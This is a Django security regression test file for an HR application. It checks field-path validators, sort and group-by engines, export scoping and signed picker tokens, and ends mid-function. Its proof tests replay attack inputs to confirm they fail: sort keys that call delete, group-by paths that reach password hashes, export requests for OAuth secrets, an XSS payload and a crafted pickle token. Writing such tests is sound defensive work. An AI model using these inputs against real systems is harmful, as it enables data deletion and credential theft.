"""Field-path validation, export scope and picker-token regression tests."""

from __future__ import annotations

import base64
import csv
import html
import io
import json
import pickle
import re
import secrets
from datetime import date, timedelta
from unittest import mock

import pandas as pd
from django import forms
from django.core import signing
from django.http import QueryDict
from django.test import RequestFactory, SimpleTestCase, TestCase
from django.urls import reverse
from django.utils import timezone
from rest_framework.exceptions import ValidationError
from rest_framework_simplejwt.tokens import AccessToken

from attendance.models import Attendance, AttendanceLateComeEarlyOut
from base.methods import sortby as fbv_sortby
from base.models import Holidays
from employee.models import Employee, EmployeeNote, EmployeeWorkInformation
from horilla.export_safety import export_column_allowed, export_value_allowed
from horilla.field_paths import FieldPathError, is_valid_field_path, validate_field_path
from horilla.group_by import group_by_queryset
from horilla.horilla_middlewares import _thread_locals
from horilla.nested_group_by import nested_group_by_queryset
from horilla.testkit import make_company, make_employee, make_user
from horilla.testkit.factories import (
    make_attendance,
    make_candidate,
    make_leave_request,
    make_leave_type,
    make_recruitment,
)
from horilla.tests.security.base import PASSWORD, SecurityProofCase
from horilla_api.api_methods.base.methods import groupby_queryset
from horilla_auth.models import HorillaUser
from horilla_views.cbv_methods import sortby as cbv_sortby
from horilla_views.templatetags.generic_template_filters import getattribute
from horilla_widgets.generic_ajax import (
    QUERYSET_TOKEN_SALT,
    dump_queryset,
    load_queryset,
)

# ======================================================================
# Field paths from a request: the validator, and each engine that takes one.
# ======================================================================

USER = "employee_user_id"


class ValidatorTests(SimpleTestCase):
    def test_accepts_the_paths_real_screens_use(self):
        for model, path in [
            (Attendance, "attendance_date"),
            (Attendance, "employee_id"),
            (Attendance, "shift_id"),
            (Attendance, "employee_id__employee_work_info__department_id"),
            (Attendance, "employee_id__employee_work_info__job_position_id"),
            (Employee, "employee_work_info__department_id"),
            (Employee, "employee_work_info__reporting_manager_id"),
            (Employee, "pk"),
            (Employee, "employee_first_name"),
            (
                AttendanceLateComeEarlyOut,
                "attendance_id__employee_id__employee_work_info__department_id",
            ),
        ]:
            with self.subTest(path=path):
                self.assertEqual(validate_field_path(model, path), path)

    def test_refuses_password_fields_however_they_are_reached(self):
        for path in [
            f"employee_id__{USER}__password",
            f"{USER}__password",
            "password",
            "employee_id__employee_work_info__reporting_manager_id__"
            f"{USER}__password",
        ]:
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(Attendance, path))

    def test_never_reads_into_the_user_model(self):
        self.assertFalse(
            is_valid_field_path(Attendance, f"employee_id__{USER}__username")
        )
        self.assertFalse(is_valid_field_path(Attendance, f"employee_id__{USER}__email"))
        # ending on the relation itself is allowed: it shows only the user's name
        self.assertTrue(is_valid_field_path(Employee, USER))

    def test_refuses_bank_salary_and_secret_fields(self):
        for model, path in [
            (Attendance, "employee_id__employee_bank_details__account_number"),
            (Attendance, "employee_id__employee_bank_details"),
            (Attendance, "employee_id__employee_work_info__basic_salary"),
            (Employee, "employee_work_info__basic_salary"),
        ]:
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(model, path))

    def test_refuses_methods_properties_private_and_unknown_names(self):
        for path in [
            "delete",
            "save",
            "get_full_name",
            "employee_id__delete",
            "_state",
            "employee_id___state",
            "__class__",
            "no_such_field",
            "",
            "employee_id__",
            "__",
        ]:
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(Attendance, path))

    def test_refuses_too_deep_long_and_non_string_paths(self):
        self.assertFalse(
            is_valid_field_path(
                Attendance,
                "employee_id__employee_work_info__reporting_manager_id__"
                "employee_work_info__department_id__company_id__hq",
            )
        )
        self.assertFalse(is_valid_field_path(Attendance, "a" * 500))
        for bad in (None, 5, ["x"], b"attendance_date"):
            self.assertFalse(is_valid_field_path(Attendance, bad))

    def test_cannot_continue_through_a_model_already_visited(self):
        # Employee -> work info -> manager (an Employee again) is fine as a last stop,
        # but going on into that other employee's own relations is not.
        self.assertTrue(
            is_valid_field_path(Employee, "employee_work_info__reporting_manager_id")
        )
        self.assertFalse(
            is_valid_field_path(
                Employee,
                "employee_work_info__reporting_manager_id__employee_work_info",
            )
        )

    def test_does_not_follow_to_many_relations_to_other_peoples_rows(self):
        from base.models import Department

        for path in (
            "employeeworkinformation__employee_id__phone",
            "employeeworkinformation__employee_id__employee_work_info__job_position_id",
        ):
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(Department, path))
        # one last part after a to-many hop is what real screens use
        from recruitment.models import Candidate

        self.assertTrue(
            is_valid_field_path(Candidate, "rejected_candidate__reject_reason_id")
        )

    def test_every_protected_model_name_exists(self):
        # A misspelt label would silently protect nothing.
        from django.apps import apps

        from horilla.field_paths import DENIED_MODELS

        for label in DENIED_MODELS:
            app_label = label.split(".")[0]
            if not apps.is_installed(app_label):
                continue  # optional app, not enabled here
            with self.subTest(label=label):
                apps.get_model(label)

    def test_every_model_with_a_secret_field_is_classified(self):
        # A new credential store must be added to DENIED_MODELS (or, if it is
        # ordinary data, to SECRET_FIELD_ALLOWED) before this test passes.
        from django.apps import apps

        from horilla.field_paths import DENIED_MODELS, SECRET_FIELD_ALLOWED, SECRET_PART

        unclassified = [
            model._meta.label_lower
            for model in apps.get_models()
            if any(SECRET_PART.search(f.name) for f in model._meta.concrete_fields)
            and model._meta.label_lower not in DENIED_MODELS
            and model._meta.label_lower not in SECRET_FIELD_ALLOWED
            # history tables mirror their source model
            and not model._meta.label_lower.split(".")[1].startswith("historical")
        ]
        self.assertEqual(unclassified, [])

    def test_a_department_cannot_list_its_employees(self):
        from base.models import Department
        from recruitment.models import Candidate as CandidateModel

        for path in ("employeeworkinformation__mobile",):
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(Department, path))
        # ending on the relation only shows names: tickets are grouped by assignee
        from helpdesk.models import Ticket

        self.assertTrue(is_valid_field_path(Ticket, "assigned_to"))
        # no to-many hop may go on into personal records, listed or not
        from onboarding.models import OnboardingCandidate

        for model, path in [
            (Department, "employeeworkinformation__employee_id__phone"),
            (Ticket, "assigned_to__phone"),
            (Ticket, "assigned_to__employee_work_info__mobile"),
        ]:
            with self.subTest(path=path):
                self.assertFalse(is_valid_field_path(model, path))
        self.assertIsNotNone(CandidateModel, OnboardingCandidate)

    def test_only_one_error_type_for_bad_input(self):
        with self.assertRaises(FieldPathError):
            validate_field_path(Attendance, f"employee_id__{USER}__password")


class EngineTests(TestCase):
    @classmethod
    def setUpTestData(cls):
        cls.company = make_company("Fp Co")
        cls.user = make_user("fp_one")
        cls.me = make_employee(
            company=cls.company, email="fp1@test.horilla", user=cls.user
        )
        cls.other = make_employee(
            company=cls.company, email="fp2@test.horilla", user=make_user("fp_two")
        )
        day = date(2026, 12, 1)
        make_attendance(employee=cls.me, attendance_date=day)
        make_attendance(employee=cls.other, attendance_date=day)
        cls.bad = f"employee_id__{USER}__password"

    def test_group_by_refuses_a_password_path(self):
        with self.assertRaises(FieldPathError):
            group_by_queryset(Attendance.objects.all(), self.bad)

    def test_group_by_still_groups_by_a_normal_field(self):
        from types import SimpleNamespace

        request = RequestFactory().get("/")
        request.user = self.user
        with mock.patch(
            "horilla.group_by._thread_locals", SimpleNamespace(request=request)
        ):
            groups = group_by_queryset(
                Attendance.objects.all(), "employee_id", records_per_page=10
            )
        self.assertEqual(len(groups), 2)

    def test_nested_group_by_refuses_a_password_path_at_any_level(self):
        for fields in (
            [self.bad],
            ["employee_id", self.bad],
            [self.bad, "employee_id"],
        ):
            with self.subTest(fields=fields):
                with self.assertRaises(FieldPathError):
                    nested_group_by_queryset(Attendance.objects.all(), fields)

    def test_api_group_by_answers_400_not_a_hash(self):
        request = RequestFactory().get("/api/x/", {"groupby_field": self.bad})
        with self.assertRaises(ValidationError):
            groupby_queryset(
                request, "/api/x/?groupby_field=x", self.bad, Attendance.objects.all()
            )

    def test_api_group_by_still_works_for_a_normal_field(self):
        request = RequestFactory().get("/api/x/", {"groupby_field": "employee_id"})
        request.query_params = request.GET
        response = groupby_queryset(
            request,
            "/api/x/?groupby_field=employee_id",
            "employee_id",
            Attendance.objects.all(),
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(len(response.data["results"]), 2)


class ViewEndpointTests(TestCase):
    """A tampered group-by path is refused with a 400, not a crash, on the older
    view-based screens that call the group-by engine directly."""

    @classmethod
    def setUpTestData(cls):
        cls.company = make_company("Fbv Co")
        cls.user = make_user("fbv_one")
        cls.me = make_employee(
            company=cls.company, email="fbv@test.horilla", user=cls.user
        )
        make_attendance(employee=cls.me, attendance_date=date(2026, 12, 1))

    def test_a_password_path_on_a_view_based_screen_is_a_400(self):
        self.client.force_login(self.user)
        response = self.client.get(
            "/attendance/filter-own-attendance/",
            {"field": f"employee_id__{USER}__password"},
            HTTP_HX_REQUEST="true",
        )
        # Refused, not served. Django answers a tampered path with 400; Horilla's
        # error middleware shows its not-found page (404) on some databases.
        self.assertIn(response.status_code, (400, 404))
        self.assertNotIn(self.user.password.encode(), response.content)

    def test_a_normal_field_still_groups(self):
        self.client.force_login(self.user)
        response = self.client.get(
            "/attendance/filter-own-attendance/",
            {"field": "employee_id"},
            HTTP_HX_REQUEST="true",
        )
        self.assertEqual(response.status_code, 200)


class SortTests(TestCase):
    @classmethod
    def setUpTestData(cls):
        cls.company = make_company("Sort Co")
        cls.people = [
            make_employee(
                company=cls.company,
                email=f"s{i}@test.horilla",
                first_name=name,
                user=make_user(f"s_{i}"),
            )
            for i, name in enumerate(["Cara", "Abe", "Bea"])
        ]

    def _request(self):
        request = RequestFactory().get("/")
        request.session = mock.MagicMock(session_key="sess-fp")
        return request

    def _sort(self, key, **kwargs):
        from types import SimpleNamespace

        with mock.patch(
            "horilla_views.cbv_methods._thread_locals",
            SimpleNamespace(request=self._request()),
        ):
            return cbv_sortby(
                QueryDict(f"sortby={key}"), Employee.objects.all(), "sortby", **kwargs
            )

    def test_sort_by_delete_deletes_nothing(self):
        before = Employee.objects.count()
        for key in ("delete", f"{USER}__delete", "get_full_name__delete"):
            with self.subTest(key=key):
                result = self._sort(key)
                self.assertEqual(len(list(result)), before)
        self.assertEqual(Employee.objects.count(), before)
        self.assertEqual(
            type(self.people[0]).objects.filter(pk=self.people[0].pk).count(), 1
        )

    def test_sort_by_a_password_path_is_ignored(self):
        result = self._sort(f"{USER}__password")
        self.assertEqual({e.pk for e in result}, {e.pk for e in Employee.objects.all()})

    def test_a_plain_field_still_sorts(self):
        names = [e.employee_first_name for e in self._sort("employee_first_name")]
        ordered = sorted(names, key=str.lower)
        self.assertIn(names, (ordered, ordered[::-1]))
        self.assertEqual(len(names), 3)

    def test_a_declared_method_column_is_still_trusted(self):
        result = self._sort("get_full_name", declared={"get_full_name"})
        self.assertEqual(len(list(result)), 3)

    def test_the_older_sort_ignores_a_password_path(self):
        request = RequestFactory().get("/", {"orderby": f"{USER}__password"})
        request.user = self.people[0].employee_user_id
        result = fbv_sortby(request, Employee.objects.all(), "orderby")
        self.assertIsNone(result.query.order_by[0] if result.query.order_by else None)


class GetattributeTests(SimpleTestCase):
    def test_never_runs_a_method_that_changes_data(self):
        class Row:
            deleted = False

            def delete(self):
                Row.deleted = True

            delete.alters_data = True

            def label(self):
                return "ok"

        self.assertEqual(getattribute(Row(), "delete"), "")
        self.assertFalse(Row.deleted)

    def test_ordinary_methods_still_render(self):
        class Row:
            def label(self):
                return "ok"

        self.assertEqual(getattribute(Row(), "label"), "ok")

    def test_private_names_are_refused(self):
        class Row:
            _secret = "x"

        self.assertEqual(getattribute(Row(), "_secret"), "")


# ======================================================================
# Proofs for C1, C3, FW-03 / X-02, FW-05 and X-07 / FW-14 (security review 2026-12-10).
# ======================================================================

# ---------------------------------------------------------------------------
# Harmless pickle sentinel for X-07: unpickling it calls _record_unpickle(),
# which only flips a flag in this module. No command is executed.
# ---------------------------------------------------------------------------
SENTINEL_CALLS: list[str] = []


def _record_unpickle(tag):
    SENTINEL_CALLS.append(tag)
    return tag


class _Sentinel:
    def __reduce__(self):
        return (_record_unpickle, ("x07-sentinel",))


def _hash_needles(user):
    """The stored hash, plus its digest part (survives any URL/JSON quoting of '$')."""
    user.refresh_from_db()
    pw = user.password
    return [pw, pw.split("$")[-1]]


class G5Proofs(SecurityProofCase):
    @classmethod
    def setUpTestData(cls):
        super().setUpTestData()
        # A user who created HR data (stands in for HR/admin). Its password hash
        # is the needle the group-by tests look for; its row the C1 test protects.
        cls.creator = make_user("holiday_creator", password="Creator-Secret-123")
        cls.holiday_a = Holidays.objects.create(
            name="Proof Day A",
            start_date=date(2026, 1, 26),
            end_date=date(2026, 1, 26),
            company_id=cls.company_a,
        )
        cls.holiday_b = Holidays.objects.create(
            name="Proof Day B",
            start_date=date(2026, 8, 15),
            end_date=date(2026, 8, 15),
            company_id=cls.company_a,
        )
        Holidays.objects.filter(pk__in=[cls.holiday_a.pk, cls.holiday_b.pk]).update(
            created_by=cls.creator
        )

    # ------------------------------------------------------------------ C1
    def test_exploit_C1_sortby_delete(self):
        """Employee opens holiday-filter/?sortby=delete and every holiday row is deleted."""
        ids = [self.holiday_a.pk, self.holiday_b.pk]
        self.client_as("employee").get(
            "/holiday-filter/", {"sortby": "delete"}, **self.HTMX
        )
        self.assertEqual(
            Holidays._base_manager.filter(pk__in=ids).count(),
            2,
            "sortby=delete deleted holiday rows",
        )

    def test_exploit_C1_created_by_delete(self):
        """Employee opens holiday-filter/?sortby=created_by__delete and the creator's user account is deleted."""
        self.client_as("employee").get(
            "/holiday-filter/", {"sortby": "created_by__delete"}, **self.HTMX
        )
        self.assertTrue(
            HorillaUser.objects.filter(pk=self.creator.pk).exists(),
            "sortby=created_by__delete deleted the creator's user account",
        )

    # ------------------------------------------------------------------ C3
    def test_exploit_C3_web_fbv_group_by(self):
        """Report groups own attendance by the manager's password field and reads the manager's hash."""
        make_attendance(employee=self.report, attendance_date=date(2026, 12, 1))
        r = self.client_as("report").get(
            "/attendance/filter-own-attendance/",
            {
                "field": "employee_id__employee_work_info__reporting_manager_id__"
                "employee_user_id__password"
            },
            **self.HTMX,
        )
        self.assertNotEqual(r.status_code, 500, "view crashed; proof inconclusive")
        self.assertNotLeaked(r, *_hash_needles(self.manager_user))

    def test_exploit_C3_generic_list_field(self):
        """Employee groups the holiday list by created_by__password and reads the creator's hash."""
        r = self.client_as("employee").get(
            "/holiday-filter/",
            {"field": "created_by__password", "filter_applied": "on"},
            **self.HTMX,
        )
        self.assertNotEqual(r.status_code, 500, "view crashed; proof inconclusive")
        self.assertNotLeaked(r, *_hash_needles(self.creator))

    def test_exploit_C3_generic_list_nested_fields(self):
        """Employee nested-groups the holiday list by created_by__password and reads the creator's hash."""
        r = self.client_as("employee").get(
            "/holiday-filter/",
            {"nested_fields": "created_by__password", "filter_applied": "on"},
            **self.HTMX,
        )
        self.assertNotEqual(r.status_code, 500, "view crashed; proof inconclusive")
        self.assertNotLeaked(r, *_hash_needles(self.creator))

    def test_exploit_C3_api_groupby_field(self):
        """Report calls the ticket API with groupby_field=...manager...__password and reads the manager's hash."""
        from helpdesk.models import Ticket, TicketType

        ttype = TicketType.objects.create(
            title="Proof", type="suggestion", prefix="PRF"
        )
        Ticket.objects.create(
            title="Proof ticket",
            employee_id=self.report,
            ticket_type=ttype,
            description="proof",
            priority="low",
            assigning_type="employee",
            raised_on=str(self.manager.pk),
        )
        token = str(AccessToken.for_user(self.report_user))
        from django.test import Client

        r = Client().get(
            "/api/v1/helpdesk/ticket/",
            {
                "groupby_field": "employee_id__employee_work_info__"
                "reporting_manager_id__employee_user_id__password"
            },
            HTTP_AUTHORIZATION=f"Bearer {token}",
        )
        self.assertNotEqual(r.status_code, 500, "view crashed; proof inconclusive")
        self.assertNotLeaked(r, *_hash_needles(self.manager_user))

    # ------------------------------------------------------- FW-03 / X-02
    def _export(self, persona, model, ids, columns):
        return self.client_as(persona).post(
            f"/export-list-view/x/?model={model}",
            {"ids": json.dumps(ids), "columns": json.dumps(columns), "format": "csv"},
        )

    def test_exploit_FW03_employee_exports_colleague_notes(self):
        """Ordinary employee exports a colleague's private HR notes via ?model=employee.EmployeeNote."""
        note = EmployeeNote.objects.create(
            employee_id=self.colleague,
            updated_by=self.hr,
            description="FW03-PRIVATE-NOTE-SENTINEL",
        )
        r = self._export(
            "employee",
            "employee.EmployeeNote",
            [note.pk],
            [["Note", "description"], ["Who", "employee_id"]],
        )
        self.assertNotLeaked(r, "FW03-PRIVATE-NOTE-SENTINEL")

    def test_exploit_X02_google_refresh_token_exportable(self):
        """HR exports Employee with google_credential__refresh_token/client_secret columns."""
        from horilla_meet.models import GoogleCredential

        GoogleCredential.objects.create(
            employee_id=self.colleague,
            token="X02-ACCESS-SENTINEL",
            refresh_token="X02-REFRESH-SENTINEL",
            token_uri="https://oauth2.example.invalid/token",
            client_id="X02-CLIENT-ID",
            client_secret="X02-CLIENT-SECRET-SENTINEL",
            scopes="calendar",
            expires_at="2027-01-01T00:00:00Z",
        )
        r = self._export(
            "hr_manager",
            "employee.Employee",
            [self.colleague.pk],
            [
                ["a", "google_credential__refresh_token"],
                ["b", "google_credential__client_secret"],
                ["c", "google_credential__token"],
            ],
        )
        self.assertNotLeaked(
            r,
            "X02-REFRESH-SENTINEL",
            "X02-CLIENT-SECRET-SENTINEL",
            "X02-ACCESS-SENTINEL",
        )

    def test_exploit_X02_candidate_portal_password_exportable(self):
        """HR exports recruitment.Candidate with the portal_password column and gets the hash."""
        rec = make_recruitment(company=self.company_a)
        cand = make_candidate(recruitment=rec, email="cand-x02@test.horilla")
        cand.issue_portal_password("Cand-Portal-Pass-1")
        cand.refresh_from_db()
        self.assertTrue(cand.portal_password)
        r = self._export(
            "hr_manager",
            "recruitment.Candidate",
            [cand.pk],
            [["pw", "portal_password"]],
        )
        self.assertNotLeaked(
            r, cand.portal_password, cand.portal_password.split("$")[-1]
        )

    # ------------------------------------------------------------------ FW-05
    def test_exploit_FW05_view_id_reflected(self):
        """NOT REPRODUCED: ?view_id=<script> on a generic list is never rendered, because HorillaListView.get_context_data always calls reverse("export-list", short_id=view_id) (slug-only route), which raises NoReverseMatch for any non-slug value; login_required turns that into the went_wrong 404 page. Slug characters alone cannot leave the id/CSS/JS-string contexts."""
        payload = '"><script>alert("fw05")</script>'
        for url in ("/attendance/my-attendance-list/",):
            with self.subTest(url=url):
                r = self.client_as("employee").get(
                    url, {"view_id": payload}, **self.HTMX
                )
                self.assertNotIn('<script>alert("fw05")</script>', r.content.decode())
                self.assertNotIn('id=""><script>', r.content.decode())

    # --------------------------------------------------------- X-07 / FW-14
    def test_exploit_X07_picker_token_unpickles(self):
        """Employee posts a validly signed token whose payload is a pickle; the server must not unpickle it."""
        SENTINEL_CALLS.clear()
        payload = base64.b64encode(pickle.dumps(_Sentinel())).decode("ascii")
        from horilla_widgets.generic_ajax import QUERYSET_TOKEN_SALT

        token = signing.dumps(payload, salt=QUERYSET_TOKEN_SALT, compress=True)
        r = self.client_as("employee").post(
            "/horilla-widget/employee-picker-ids/", {"token": token}
        )
        self.assertIn(r.status_code, (400, 403), f"status {r.status_code}")
        self.assertEqual(
            SENTINEL_CALLS,
            [],
            "the signed token was passed to pickle.loads: the sentinel callable ran",
        )


# ======================================================================
# Quick export and employee-picker token: what legitimate users keep, what is refused.
# ======================================================================

EXPORT_ACTION = re.compile(r'action="([^"]*/export-list-view/[^"]*)"')


class ExportAccessTests(SecurityProofCase):
    @classmethod
    def setUpTestData(cls):
        super().setUpTestData()
        cls.own_att = make_attendance(
            employee=cls.employee, attendance_date=date(2026, 11, 2)
        )
        cls.colleague_att = make_attendance(
            employee=cls.colleague, attendance_date=date(2026, 11, 3)
        )
        leave_type = make_leave_type("Export Annual")
        cls.own_leave = make_leave_request(
            employee=cls.employee,
            leave_type=leave_type,
            start_date=date(2026, 11, 9),
            end_date=date(2026, 11, 9),
            status="requested",
        )
        cls.colleague_leave = make_leave_request(
            employee=cls.colleague,
            leave_type=leave_type,
            start_date=date(2026, 11, 10),
            end_date=date(2026, 11, 10),
            status="requested",
        )
        leave_model = type(cls.own_leave)
        leave_model.objects.filter(pk=cls.own_leave.pk).update(
            description="OWN-LEAVE-SENTINEL"
        )
        leave_model.objects.filter(pk=cls.colleague_leave.pk).update(
            description="COLLEAGUE-LEAVE-SENTINEL"
        )
        cls.recruitment = make_recruitment(company=cls.company_a)
        cls.candidate = make_candidate(
            recruitment=cls.recruitment,
            email="export-cand@test.horilla",
            name="Exportable Candidate",
        )

    # -- helpers ------------------------------------------------------------

    def _export_link(self, client, url):
        page = client.get(url, **self.HTMX)
        self.assertEqual(page.status_code, 200, url)
        found = EXPORT_ACTION.search(page.content.decode())
        self.assertIsNotNone(found, f"no export link on {url}")
        link = html.unescape(found.group(1))
        self.assertIn("scope=", link, "the export link carries no signed scope")
        return link

    def _post(self, client, link, ids, columns, fmt="csv"):
        return client.post(
            link,
            {"ids": json.dumps(ids), "columns": json.dumps(columns), "format": fmt},
        )

    @staticmethod
    def _text(response):
        return response.content.decode("utf-8", errors="ignore")

    # -- legitimate exports through the list pages ---------------------------

    def test_employee_exports_own_attendance_from_my_attendance(self):
        client = self.client_as("employee")
        link = self._export_link(client, reverse("my-attendance-list"))
        r = self._post(
            client,
            link,
            [self.own_att.pk, self.colleague_att.pk],
            [["Employee", "employee_id"], ["Date", "attendance_date"]],
        )
        self.assertEqual(r.status_code, 200)
        text = self._text(r)
        self.assertIn("Employee Proof", text)
        self.assertNotIn("Colleague Proof", text)

    def test_employee_exports_own_leave_requests(self):
        client = self.client_as("employee")
        link = self._export_link(client, reverse("user-request-filter"))
        r = self._post(
            client,
            link,
            [self.own_leave.pk, self.colleague_leave.pk],
            [["Description", "description"]],
        )
        self.assertEqual(r.status_code, 200)
        text = self._text(r)
        self.assertIn("OWN-LEAVE-SENTINEL", text)
        self.assertNotIn("COLLEAGUE-LEAVE-SENTINEL", text)

    def test_hr_exports_everyones_leave_requests(self):
        client = self.client_as("hr_manager")
        link = self._export_link(client, reverse("request-filter"))
        r = self._post(
            client,
            link,
            [self.own_leave.pk, self.colleague_leave.pk],
            [["Description", "description"]],
        )
        text = self._text(r)
        self.assertIn("OWN-LEAVE-SENTINEL", text)
        self.assertIn("COLLEAGUE-LEAVE-SENTINEL", text)

    def test_hr_exports_the_employee_list(self):
        client = self.client_as("hr_manager")
        link = self._export_link(client, reverse("employees-list"))
        r = self._post(
            client,
            link,
            [self.employee.pk, self.colleague.pk],
            [["First name", "employee_first_name"], ["Email", "email"]],
        )
        self.assertEqual(r.status_code, 200)
        text = self._text(r)
        self.assertIn("employee@test.horilla", text)
        self.assertIn("colleague@test.horilla", text)

    def test_hr_exports_the_candidate_list_without_the_portal_hash(self):
        self.candidate.issue_portal_password("Export-Portal-1")
        self.candidate.refresh_from_db()
        client = self.client_as("hr_manager")
        link = self._export_link(client, reverse("list-candidate"))
        r = self._post(
            client,
            link,
            [self.candidate.pk],
            [["Name", "name"], ["Email", "email"], ["Pw", "portal_password"]],
        )
        text = self._text(r)
        self.assertIn("Exportable Candidate", text)
        self.assertNotIn(self.candidate.portal_password.split("$")[-1], text)

    # -- refused -------------------------------------------------------------

    def test_another_users_scope_is_not_honoured(self):
        """An HR page's export link, replayed by an employee, gives the employee nothing."""
        hr_link = self._export_link(
            self.client_as("hr_manager"), reverse("request-filter")
        )
        r = self._post(
            self.client_as("employee"),
            hr_link,
            [self.colleague_leave.pk],
            [["Description", "description"]],
        )
        self.assertNotIn("COLLEAGUE-LEAVE-SENTINEL", self._text(r))

    def test_scope_for_another_model_is_not_honoured(self):
        client = self.client_as("employee")
        link = self._export_link(client, reverse("my-attendance-list"))
        note = EmployeeNote.objects.create(
            employee_id=self.colleague,
            updated_by=self.hr,
            description="SCOPE-SWAP-NOTE",
        )
        swapped = re.sub(r"model=[^&]+", "model=employee.EmployeeNote", link)
        self.assertNotEqual(swapped, link)
        r = self._post(client, swapped, [note.pk], [["Note", "description"]])
        self.assertNotIn("SCOPE-SWAP-NOTE", self._text(r))

    def test_without_a_scope_only_view_permission_holders_get_rows(self):
        url = reverse("export-list", args=["x"]) + "?model=attendance.Attendance"
        columns = [["Employee", "employee_id"]]
        ids = [self.own_att.pk, self.colleague_att.pk]
        employee_text = self._text(
            self._post(self.client_as("employee"), url, ids, columns)
        )
        self.assertNotIn("Colleague Proof", employee_text)
        self.assertNotIn("Employee Proof", employee_text)
        hr_text = self._text(
            self._post(self.client_as("hr_manager"), url, ids, columns)
        )
        self.assertIn("Colleague Proof", hr_text)
        self.assertIn("Employee Proof", hr_text)

    def test_credential_models_are_never_exported(self):
        from horilla_meet.models import GoogleCredential

        cred = GoogleCredential.objects.create(
            employee_id=self.colleague,
            token="T",
            refresh_token="EXPORT-REFRESH",
            token_uri="https://oauth2.example.invalid/token",
            client_id="C",
            client_secret="S",
            scopes="calendar",
            expires_at="2027-01-01T00:00:00Z",
        )
        r = self._post(
            self.client_as("superuser"),
            reverse("export-list", args=["x"]) + "?model=horilla_meet.GoogleCredential",
            [cred.pk],
            [["r", "refresh_token"]],
        )
        self.assertNotIn("EXPORT-REFRESH", self._text(r))

    def test_csv_cells_are_neutralised(self):
        Employee.objects.filter(pk=self.colleague.pk).update(
            employee_last_name="=HYPERLINK(1)"
        )
        r = self._post(
            self.client_as("hr_manager"),
            reverse("export-list", args=["x"]) + "?model=employee.Employee",
            [self.colleague.pk],
            [["Last", "employee_last_name"]],
        )
        rows = list(csv.reader(io.StringIO(self._text(r))))
        self.assertEqual(rows[-1], ["'=HYPERLINK(1)"])

    # -- column rules --------------------------------------------------------

    def test_column_rules(self):
        for path in (
            "employee_first_name",
            "employee_work_info__department_id",
            "employee_work_info__reporting_manager_id__employee_first_name",
            "get_full_name",
            "employee_user_id",
        ):
            self.assertTrue(export_column_allowed(Employee, path), path)
        for path in (
            "google_credential__refresh_token",
            "google_credential__client_secret",
            "google_credential__client_id",
            "employee_user_id__email",
            "employee_user_id__password",
            "a__b__c__d__e__f__g",
            "_state__db",
            "api_key",
            "x__private_key",
            "signature",
        ):
            self.assertFalse(export_column_allowed(Employee, path), path)
        from leave.models import LeaveAllocationRequest
        from recruitment.models import Candidate

        self.assertFalse(export_column_allowed(Candidate, "portal_password"))
        self.assertTrue(
            export_column_allowed(LeaveAllocationRequest, "created_by__employee_get")
        )
        self.assertFalse(
            export_column_allowed(LeaveAllocationRequest, "created_by__email")
        )

    def test_runtime_walk_stops_at_users_and_credentials(self):
        self.assertTrue(export_value_allowed(self.employee_user, "employee_get"))
        self.assertFalse(export_value_allowed(self.employee_user, "email"))
        self.assertTrue(export_value_allowed(self.employee, "email"))


class PickerTokenTests(SecurityProofCase):
    def test_token_is_signed_json_without_a_query_object(self):
        token = dump_queryset(Employee.objects.filter(pk=self.colleague.pk), user_pk=1)
        payload = signing.loads(token, salt=QUERYSET_TOKEN_SALT)
        self.assertEqual(payload["v"], 2)
        self.assertEqual(payload["m"], "employee.employee")
        self.assertEqual(payload["u"], 1)
        self.assertEqual(payload["r"], [[self.colleague.pk, self.colleague.pk]])

    def test_round_trip_keeps_exactly_the_fields_rows(self):
        wanted = [self.employee.pk, self.colleague.pk, self.hr.pk]
        token = dump_queryset(Employee.objects.filter(pk__in=wanted))
        self.assertEqual(
            sorted(load_queryset(token).values_list("pk", flat=True)), sorted(wanted)
        )

    def test_many_scattered_ids_round_trip(self):
        scattered = sorted(Employee.objects.values_list("pk", flat=True))[::2]
        token = dump_queryset(Employee.objects.filter(pk__in=scattered))
        with mock.patch("horilla_widgets.generic_ajax.MAX_RANGE_CONDITIONS", 1):
            got = sorted(load_queryset(token).values_list("pk", flat=True))
        self.assertEqual(got, scattered)

    def test_picker_endpoint_serves_its_own_users_token(self):
        token = dump_queryset(
            Employee.objects.filter(pk=self.colleague.pk),
            user_pk=self.employee_user.pk,
        )
        r = self.client_as("employee").post(
            reverse("employee-picker-ids"), {"token": token}
        )
        self.assertEqual(r.status_code, 200, r.content)
        self.assertEqual(r.json()["ids"], [self.colleague.pk])

    def test_picker_endpoint_refuses_another_users_token(self):
        token = dump_queryset(
            Employee.objects.filter(pk=self.colleague.pk), user_pk=self.hr_user.pk
        )
        r = self.client_as("employee").post(
            reverse("employee-picker-ids"), {"token": token}
        )
        self.assertEqual(r.status_code, 400)

    def test_old_format_tokens_are_refused(self):
        token = signing.dumps(
            "b2xkLWZvcm1hdA==", salt=QUERYSET_TOKEN_SALT, compress=True
        )
        r = self.client_as("employee").post(
            reverse("employee-picker-ids"), {"token": token}
        )
        self.assertEqual(r.status_code, 400)

    def test_widget_issues_a_token_for_the_viewing_user(self):
        """The picker in a real form carries a token bound to whoever drew it."""
        from horilla_widgets.widgets.select_widgets import HorillaMultiSelectWidget

        colleague_pk = self.colleague.pk

        class _Form(forms.Form):
            people = forms.ModelMultipleChoiceField(
                queryset=Employee.objects.filter(pk=colleague_pk),
                widget=HorillaMultiSelectWidget(),
            )

        class _Request:
            user = self.employee_user
            session = {}
            GET = {}

        previous = getattr(_thread_locals, "request", None)
        _thread_locals.request = _Request()
        try:
            widget = _Form().fields["people"].widget
            context = widget.get_context("people", [], {})
        finally:
            _thread_locals.request = previous
        payload = signing.loads(context["picker_token"], salt=QUERYSET_TOKEN_SALT)
        self.assertEqual(payload["u"], self.employee_user.pk)
        self.assertEqual(payload["r"], [[colleague_pk, colleague_pk]])


class BankDetailsExportNeedsViewPermission(SecurityProofCase):
    """The export permission alone is not enough for bank details rows."""

    def test_export_permission_alone_gets_no_bank_rows(self):
        from django.contrib.auth.models import Permission
        from django.test import RequestFactory

        from employee.models import EmployeeBankDetails
        from horilla_views.views import _export_row_scope

        EmployeeBankDetails.objects.create(
            employee_id=self.colleague, bank_name="B", account_number="123456"
        )
        (
            self.employee_user.user_permissions.add(
                Permission.objects.get(codename="export_employeebankdetails")
            )
            if Permission.objects.filter(codename="export_employeebankdetails").exists()
            else None
        )
